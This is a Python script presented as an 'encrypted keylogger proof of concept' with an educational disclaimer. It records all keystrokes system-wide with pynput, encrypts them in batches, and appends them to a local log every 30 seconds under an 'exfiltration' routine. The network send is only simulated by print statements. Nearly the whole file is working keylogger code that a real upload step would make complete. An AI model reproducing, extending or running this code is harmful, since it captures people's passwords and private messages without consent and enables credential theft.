# -----------------------------------------------------------------------------
# ENCRYPTED KEYLOGGER PROOF-OF-CONCEPT (PoC)
#
# DISCLAIMER: This script is for EDUCATIONAL and ETHICAL TESTING purposes ONLY.
# Unauthorized use of keyloggers is illegal and highly unethical.
# This PoC SIMULATES network exfiltration and runs ONLY locally.
# -----------------------------------------------------------------------------

import os
import sys
import time
import threading
import json
import base64
from datetime import datetime

from pynput import keyboard
from cryptography.fernet import Fernet

LOG_FILE_NAME = "secure_logs.json"
KEY_FILE_NAME = "secret.key"
EXFILTRATION_INTERVAL_SECONDS = 30
KILL_SWITCH_COMBINATION = {keyboard.Key.ctrl_l, keyboard.Key.alt_l, keyboard.KeyCode(char='k')}
current_keys = set()
KEY_BUFFER = []
IS_RUNNING = True

def setup_encryption():
    if os.path.exists(KEY_FILE_NAME):
        with open(KEY_FILE_NAME, 'rb') as key_file:
            key = key_file.read()
    else:
        key = Fernet.generate_key()
        with open(KEY_FILE_NAME, 'wb') as key_file:
            key_file.write(key)
        print(f"[SETUP] Generated new encryption key and saved to {KEY_FILE_NAME}")
    return Fernet(key)

FERNET = setup_encryption()

def encrypt_data(data: str) -> str:
    try:
        encrypted_bytes = FERNET.encrypt(data.encode('utf-8'))
        return encrypted_bytes.decode('utf-8')
    except Exception as e:
        print(f"[ERROR] Encryption failed: {e}")
        return "Encryption_Error"

def on_press(key):
    global KEY_BUFFER

    try:
        if key in KILL_SWITCH_COMBINATION:
            current_keys.add(key)
            if all(k in current_keys for k in KILL_SWITCH_COMBINATION):
                print("\n[KILL SWITCH] Detected Ctrl+Alt+K. Stopping keylogger.")
                stop_keylogger()
                return False
    except Exception as e:
        pass

    key_str = ''
    try:
        key_str = str(key.char)
    except AttributeError:
        if key == keyboard.Key.space:
            key_str = ' '
        elif key == keyboard.Key.enter:
            key_str = '\n[ENTER]\n'
        elif key == keyboard.Key.tab:
            key_str = '[TAB]'
        else:
            key_str = f'[{str(key).split(".")[-1].upper()}]'

    KEY_BUFFER.append(key_str)
    sys.stdout.write(key_str.replace('\n', ''))
    sys.stdout.flush()

def on_release(key):
    try:
        if key in current_keys:
            current_keys.remove(key)
    except KeyError:
        pass

def write_and_exfiltrate():
    global KEY_BUFFER
    global IS_RUNNING

    if not KEY_BUFFER:
        return

    log_data = "".join(KEY_BUFFER)
    KEY_BUFFER.clear()

    encrypted_log = encrypt_data(log_data)

    payload = {
        "timestamp": datetime.now().isoformat(),
        "encrypted_data_b64": encrypted_log,
        "bytes": len(encrypted_log.encode('utf-8'))
    }

    try:
        with open(LOG_FILE_NAME, 'a') as f:
            json.dump(payload, f)
            f.write('\n')
    except Exception as e:
        print(f"[ERROR] Failed to write local log: {e}")

    print(f"\n[EXFILTRATION] {len(log_data)} chars captured.")
    print(f"[EXFILTRATION] Attempting to send encrypted payload to local server...")
    simulate_exfiltration_network_call(payload)
    print("[EXFILTRATION] Exfiltration cycle complete. Resuming capture...")

def simulate_exfiltration_network_call(payload):
    print(f"[NETWORK SIM] Successfully prepared payload for local POST request.")
    print(f"    Payload Size: {payload['bytes']} bytes.")


def periodic_runner():
    global IS_RUNNING
    while IS_RUNNING:
        try:
            write_and_exfiltrate()
        except Exception as e:
            print(f"[FATAL ERROR IN THREAD] {e}")
        time.sleep(EXFILTRATION_INTERVAL_SECONDS)
    print("[THREAD] Periodic runner terminated.")

def stop_keylogger():
    global IS_RUNNING
    IS_RUNNING = False
    print("[STOP] Shutting down listeners and threads.")
    write_and_exfiltrate()

def main():

    print(f"[PERSISTENCE SIMULATION] Application successfully launched.")
    print(f"[LOGGER] Initialized. Capturing keys...")
    print(f"[INFO] Exfiltration cycle: every {EXFILTRATION_INTERVAL_SECONDS} seconds.")
    print(f"[KILL SWITCH] Press {keyboard.Key.ctrl_l.name} + {keyboard.Key.alt_l.name} + K simultaneously to stop.")

    exfil_thread = threading.Thread(target=periodic_runner, daemon=True)
    exfil_thread.start()

    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        try:
            listener.join()
        except Exception as e:
            print(f"[LISTENER ERROR] {e}")
        finally:
            stop_keylogger()
            print("[EXIT] Keylogger PoC shutdown complete.")


if __name__ == "__main__":
    main()
